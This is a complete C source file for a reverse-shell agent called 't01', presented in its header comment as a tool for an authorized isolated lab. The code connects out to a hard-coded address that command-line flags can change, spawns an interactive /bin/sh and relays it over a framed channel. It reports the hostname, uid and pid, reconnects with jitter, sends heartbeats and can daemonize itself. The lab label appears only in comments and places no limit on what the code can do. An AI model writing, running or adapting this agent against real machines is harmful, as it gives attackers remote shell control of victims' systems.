/*
 * t01 agent — authorized isolated-lab reverse shell.
 *
 * Behavior:
 *   - outbound TCP to 10.10.10.20:4444 (override with -t/-p for local testing only)
 *   - framed channel: INFO on connect, DATA for shell I/O, HB every 30s
 *   - reconnect after any failure with 2000 ms +/- 500 ms jitter
 *   - kill switch: if /tmp/.kill exists, terminate shell and exit(0) silently
 *
 * See README.md. This build is for an isolated lab; no persistence is installed.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define DEFAULT_HOST "10.10.10.20"
#define DEFAULT_PORT 4444

#define KILL_PATH "/tmp/.kill"
#define HB_INTERVAL_MS 30000
#define RECONNECT_BASE_MS 2000
#define RECONNECT_JITTER_MS 500
#define CONNECT_TIMEOUT_MS 5000

#define MAX_FRAME_LEN (1024u * 1024u)
#define MAX_OUT_BUF (4u * 1024u * 1024u)
#define MAX_IN_BUF (8u * 1024u * 1024u)

/* Frame types (1 byte type + 4 byte big-endian length + payload). */
enum {
    FT_INFO = 'I', /* agent metadata, sent once per connection */
    FT_DATA = 'D', /* shell stdin/stdout/stderr bytes */
    FT_HB = 'H',   /* heartbeat, zero-length payload */
    FT_EXIT = 'X'  /* peer asks agent to drop the session */
};

#define R_CONTINUE 0 /* session over -> reconnect */
#define R_QUIT 1     /* kill switch -> exit */

static int g_verbose;

static void vlog(const char *fmt, ...)
{
    va_list ap;
    if (!g_verbose)
        return;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fputc('\n', stderr);
}

/* ---------------------------------------------------------------------- */
/* Byte buffer                                                            */
/* ---------------------------------------------------------------------- */

struct buf {
    unsigned char *data;
    size_t len;
    size_t cap;
};

static int buf_reserve(struct buf *b, size_t extra)
{
    size_t need, ncap;
    unsigned char *p;

    if (extra > SIZE_MAX - b->len)
        return -1;
    need = b->len + extra;
    if (need <= b->cap)
        return 0;
    ncap = b->cap ? b->cap : 4096;
    while (ncap < need) {
        if (ncap > SIZE_MAX / 2) {
            ncap = need;
            break;
        }
        ncap *= 2;
    }
    p = realloc(b->data, ncap);
    if (!p)
        return -1;
    b->data = p;
    b->cap = ncap;
    return 0;
}

static int buf_append(struct buf *b, const void *p, size_t n)
{
    if (buf_reserve(b, n) < 0)
        return -1;
    if (n)
        memcpy(b->data + b->len, p, n);
    b->len += n;
    return 0;
}

static void buf_consume(struct buf *b, size_t n)
{
    if (n >= b->len) {
        b->len = 0;
        return;
    }
    memmove(b->data, b->data + n, b->len - n);
    b->len -= n;
}

static void buf_free(struct buf *b)
{
    free(b->data);
    b->data = NULL;
    b->len = 0;
    b->cap = 0;
}

static int queue_frame(struct buf *out, unsigned char type,
                       const void *payload, uint32_t len)
{
    uint32_t be;

    if (len > MAX_FRAME_LEN)
        return -1;
    if (buf_reserve(out, 5 + (size_t)len) < 0)
        return -1;
    be = htonl(len);
    out->data[out->len] = type;
    memcpy(out->data + out->len + 1, &be, 4);
    if (len)
        memcpy(out->data + out->len + 5, payload, len);
    out->len += 5 + (size_t)len;
    return 0;
}

static int flush_sock(int fd, struct buf *out)
{
    size_t off = 0;

    while (off < out->len) {
        ssize_t n = send(fd, out->data + off, out->len - off, MSG_NOSIGNAL);
        if (n > 0) {
            off += (size_t)n;
            continue;
        }
        if (n < 0 && errno == EINTR)
            continue;
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            break;
        buf_consume(out, off);
        return -1;
    }
    buf_consume(out, off);
    return 0;
}

/* ---------------------------------------------------------------------- */
/* Helpers                                                                */
/* ---------------------------------------------------------------------- */

static uint64_t now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000u + (uint64_t)(ts.tv_nsec / 1000000L);
}

static int kill_requested(void)
{
    struct stat st;
    return stat(KILL_PATH, &st) == 0;
}

/* Sleep the reconnect delay in 100 ms slices so the kill switch stays responsive. */
static int sleep_backoff(void)
{
    int span = 2 * RECONNECT_JITTER_MS + 1;
    int ms = RECONNECT_BASE_MS - RECONNECT_JITTER_MS + (int)(rand() % span);
    struct timespec ts;

    vlog("reconnect backoff %d ms", ms);

    while (ms > 0) {
        int step = ms > 100 ? 100 : ms;
        if (kill_requested())
            return 1;
        ts.tv_sec = 0;
        ts.tv_nsec = (long)step * 1000000L;
        nanosleep(&ts, NULL);
        ms -= step;
    }
    return kill_requested();
}

static int write_full(int fd, const void *p, size_t n)
{
    const unsigned char *q = p;

    while (n > 0) {
        ssize_t w = write(fd, q, n);
        if (w > 0) {
            q += w;
            n -= (size_t)w;
            continue;
        }
        if (w < 0 && errno == EINTR)
            continue;
        return -1;
    }
    return 0;
}

static void tune_socket(int fd)
{
    int one = 1;
#ifdef TCP_KEEPIDLE
    int idle = 30, intvl = 10, cnt = 3;
    setsockopt(fd, SOL_SOCKET, SO_KEEPALIVE, &one, sizeof one);
    setsockopt(fd, IPPROTO_TCP, TCP_KEEPIDLE, &idle, sizeof idle);
    setsockopt(fd, IPPROTO_TCP, TCP_KEEPINTVL, &intvl, sizeof intvl);
    setsockopt(fd, IPPROTO_TCP, TCP_KEEPCNT, &cnt, sizeof cnt);
#else
    (void)one;
#endif
    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof one);
}

static int connect_to(const char *host, int port)
{
    struct addrinfo hints, *res = NULL, *ai;
    char ps[16];
    int fd = -1;

    memset(&hints, 0, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    snprintf(ps, sizeof ps, "%d", port);
    if (getaddrinfo(host, ps, &hints, &res) != 0)
        return -1;

    for (ai = res; ai; ai = ai->ai_next) {
        fd = socket(ai->ai_family, ai->ai_socktype | SOCK_NONBLOCK,
                    ai->ai_protocol);
        if (fd < 0)
            continue;
        if (connect(fd, ai->ai_addr, ai->ai_addrlen) == 0)
            break;
        if (errno == EINPROGRESS) {
            struct pollfd pfd;
            pfd.fd = fd;
            pfd.events = POLLOUT;
            pfd.revents = 0;
            if (poll(&pfd, 1, CONNECT_TIMEOUT_MS) == 1) {
                int err = 0;
                socklen_t sl = sizeof err;
                if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &sl) == 0 &&
                    err == 0)
                    break;
                errno = err;
            } else if (errno == 0) {
                errno = ETIMEDOUT;
            }
        }
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    if (fd < 0)
        return -1;
    tune_socket(fd);
    return fd;
}

/* Fork /bin/sh -i with pipes; returns child pid, sets pipe fds. */
static pid_t spawn_shell(int *in_fd, int *out_fd)
{
    int to_sh[2], from_sh[2];
    pid_t pid;

    if (pipe(to_sh) < 0)
        return -1;
    if (pipe(from_sh) < 0) {
        close(to_sh[0]);
        close(to_sh[1]);
        return -1;
    }
    pid = fork();
    if (pid < 0) {
        close(to_sh[0]);
        close(to_sh[1]);
        close(from_sh[0]);
        close(from_sh[1]);
        return -1;
    }
    if (pid == 0) {
        setpgid(0, 0);
        close(to_sh[1]);
        close(from_sh[0]);
        if (dup2(to_sh[0], 0) < 0 || dup2(from_sh[1], 1) < 0 ||
            dup2(from_sh[1], 2) < 0)
            _exit(127);
        if (to_sh[0] > 2)
            close(to_sh[0]);
        if (from_sh[1] > 2)
            close(from_sh[1]);
        execl("/bin/sh", "sh", "-i", (char *)NULL);
        _exit(127);
    }
    setpgid(pid, pid);
    close(to_sh[0]);
    close(from_sh[1]);

    {
        int flags = fcntl(from_sh[0], F_GETFL, 0);
        if (flags >= 0)
            fcntl(from_sh[0], F_SETFL, flags | O_NONBLOCK);
    }
    *in_fd = to_sh[1];
    *out_fd = from_sh[0];
    return pid;
}

/* ---------------------------------------------------------------------- */
/* Session                                                                */
/* ---------------------------------------------------------------------- */

struct sess {
    int sock;
    struct buf in;  /* bytes received from peer, still unframed */
    struct buf out; /* frames waiting to be sent */
    int sh_in;      /* write end: agent -> shell stdin */
    int sh_out;     /* read end:  shell stdout/stderr -> agent */
    pid_t child;
    uint64_t next_hb;
};

static int pump_socket(struct sess *s)
{
    unsigned char chunk[65536];

    for (;;) {
        ssize_t n = recv(s->sock, chunk, sizeof chunk, 0);
        if (n > 0) {
            if (buf_append(&s->in, chunk, (size_t)n) < 0)
                return -1;
            if (s->in.len > MAX_IN_BUF)
                return -1;
            continue;
        }
        if (n == 0)
            return 1; /* peer closed */
        if (errno == EINTR)
            continue;
        if (errno == EAGAIN || errno == EWOULDBLOCK)
            return 0;
        return -1;
    }
}

static int pump_shell(struct sess *s)
{
    unsigned char chunk[65536];

    for (;;) {
        ssize_t n = read(s->sh_out, chunk, sizeof chunk);
        if (n > 0) {
            if (queue_frame(&s->out, FT_DATA, chunk, (uint32_t)n) < 0)
                return -1;
            if (s->out.len > MAX_OUT_BUF)
                return -1;
            continue;
        }
        if (n == 0)
            return 1; /* shell exited */
        if (errno == EINTR)
            continue;
        if (errno == EAGAIN || errno == EWOULDBLOCK)
            return 0;
        return -1;
    }
}

/* Returns 0 = ok, 1 = peer ended session, -1 = protocol error. */
static int handle_frames(struct sess *s)
{
    while (s->in.len >= 5) {
        unsigned char type = s->in.data[0];
        uint32_t len;

        memcpy(&len, s->in.data + 1, 4);
        len = ntohl(len);
        if (len > MAX_FRAME_LEN)
            return -1;
        if (s->in.len < 5 + (size_t)len)
            break;
        if (type == FT_DATA) {
            if (len && write_full(s->sh_in, s->in.data + 5, len) < 0)
                return -1;
        } else if (type == FT_EXIT) {
            return 1;
        }
        /* FT_HB / FT_INFO / unknown: nothing to do. */
        buf_consume(&s->in, 5 + (size_t)len);
    }
    return 0;
}

static void close_session(struct sess *s)
{
    if (s->sh_in >= 0)
        close(s->sh_in);
    if (s->sh_out >= 0)
        close(s->sh_out);
    s->sh_in = -1;
    s->sh_out = -1;

    if (s->child > 0) {
        int i;
        kill(-s->child, SIGKILL);
        kill(s->child, SIGKILL);
        for (i = 0; i < 50; i++) {
            int st;
            struct timespec ts;
            if (waitpid(s->child, &st, WNOHANG) == s->child) {
                s->child = -1;
                break;
            }
            ts.tv_sec = 0;
            ts.tv_nsec = 10 * 1000 * 1000L;
            nanosleep(&ts, NULL);
        }
        if (s->child > 0) {
            waitpid(s->child, NULL, WNOHANG);
            s->child = -1;
        }
    }
    buf_free(&s->in);
    buf_free(&s->out);
}

static int run_session(int sock)
{
    struct sess s;
    char host[128] = "?";
    char info[256];
    int reason = R_CONTINUE;
    int rc;

    memset(&s, 0, sizeof s);
    s.sock = sock;
    s.sh_in = -1;
    s.sh_out = -1;
    s.child = -1;
    s.next_hb = now_ms() + HB_INTERVAL_MS;

    (void)gethostname(host, sizeof host);
    host[sizeof host - 1] = '\0';
    snprintf(info, sizeof info, "t01 host=%s uid=%d pid=%d", host,
             (int)getuid(), (int)getpid());
    if (queue_frame(&s.out, FT_INFO, info, (uint32_t)strlen(info)) < 0)
        return R_CONTINUE;
    if (flush_sock(sock, &s.out) < 0) {
        buf_free(&s.out);
        return R_CONTINUE;
    }

    s.child = spawn_shell(&s.sh_in, &s.sh_out);
    if (s.child < 0) {
        vlog("spawn_shell failed");
        buf_free(&s.out);
        buf_free(&s.in);
        return R_CONTINUE;
    }

    for (;;) {
        uint64_t now;
        int timeout, need_out;
        struct pollfd pfds[2];

        if (kill_requested()) {
            reason = R_QUIT;
            break;
        }

        now = now_ms();
        if (now >= s.next_hb) {
            if (queue_frame(&s.out, FT_HB, NULL, 0) < 0)
                break;
            s.next_hb = now + HB_INTERVAL_MS;
            if (flush_sock(sock, &s.out) < 0)
                break;
        }
        timeout = (int)(s.next_hb - now_ms());
        if (timeout > 1000)
            timeout = 1000;
        if (timeout < 0)
            timeout = 0;
        if (s.out.len > MAX_OUT_BUF)
            break;

        need_out = s.out.len > 0;
        pfds[0].fd = sock;
        pfds[0].events = POLLIN | (need_out ? POLLOUT : 0);
        pfds[0].revents = 0;
        pfds[1].fd = s.sh_out;
        pfds[1].events = POLLIN;
        pfds[1].revents = 0;

        rc = poll(pfds, 2, timeout);
        if (rc < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        if (rc > 0) {
            if (pfds[0].revents & POLLOUT) {
                if (flush_sock(sock, &s.out) < 0)
                    break;
            }
            if (pfds[0].revents & (POLLIN | POLLHUP | POLLERR | POLLNVAL)) {
                int pr;
                if (pfds[0].revents & POLLNVAL)
                    break;
                pr = pump_socket(&s);
                if (pr < 0 || pr == 1)
                    break;
                if (handle_frames(&s) != 0)
                    break;
            }
            if (pfds[1].revents & (POLLIN | POLLHUP | POLLERR)) {
                int pr = pump_shell(&s);
                if (pr < 0 || pr == 1)
                    break;
            }
        }
        if (flush_sock(sock, &s.out) < 0)
            break;
        if (s.out.len > MAX_OUT_BUF)
            break;
    }

    vlog("session end (%s)", reason == R_QUIT ? "kill" : "reconnect");
    close_session(&s);
    return reason;
}

/* ---------------------------------------------------------------------- */
/* Main                                                                   */
/* ---------------------------------------------------------------------- */

static void daemonize(void)
{
    pid_t pid;
    int fd;

    pid = fork();
    if (pid < 0)
        _exit(1);
    if (pid > 0)
        _exit(0);
    if (setsid() < 0)
        _exit(1);
    pid = fork();
    if (pid < 0)
        _exit(1);
    if (pid > 0)
        _exit(0);
    if (chdir("/") < 0)
        _exit(1);
    fd = open("/dev/null", O_RDWR);
    if (fd >= 0) {
        (void)dup2(fd, 0);
        (void)dup2(fd, 1);
        (void)dup2(fd, 2);
        if (fd > 2)
            close(fd);
    }
}

int main(int argc, char *argv[])
{
    const char *host = DEFAULT_HOST;
    int port = DEFAULT_PORT;
    int daemon_mode = 0;
    int opt;

    while ((opt = getopt(argc, argv, "dt:p:v")) != -1) {
        switch (opt) {
        case 'd':
            daemon_mode = 1;
            break;
        case 't':
            host = optarg;
            break;
        case 'p':
            port = atoi(optarg);
            break;
        case 'v':
            g_verbose = 1;
            break;
        default:
            fprintf(stderr, "usage: %s [-d] [-v] [-t host] [-p port]\n",
                    argv[0]);
            return 2;
        }
    }
    if (port <= 0 || port > 65535)
        return 2;

    signal(SIGPIPE, SIG_IGN);
    srand((unsigned)time(NULL) ^ (unsigned)getpid());

    if (kill_requested())
        return 0;
    if (daemon_mode)
        daemonize();

    vlog("t01 start target=%s:%d", host, port);
    for (;;) {
        int fd;

        if (kill_requested())
            return 0;
        fd = connect_to(host, port);
        if (fd < 0) {
            vlog("connect failed: %s", strerror(errno));
            if (sleep_backoff())
                return 0;
            continue;
        }
        vlog("connected");
        if (run_session(fd) == R_QUIT) {
            close(fd);
            return 0;
        }
        close(fd);
        vlog("disconnected");
        if (sleep_backoff())
            return 0;
    }
}
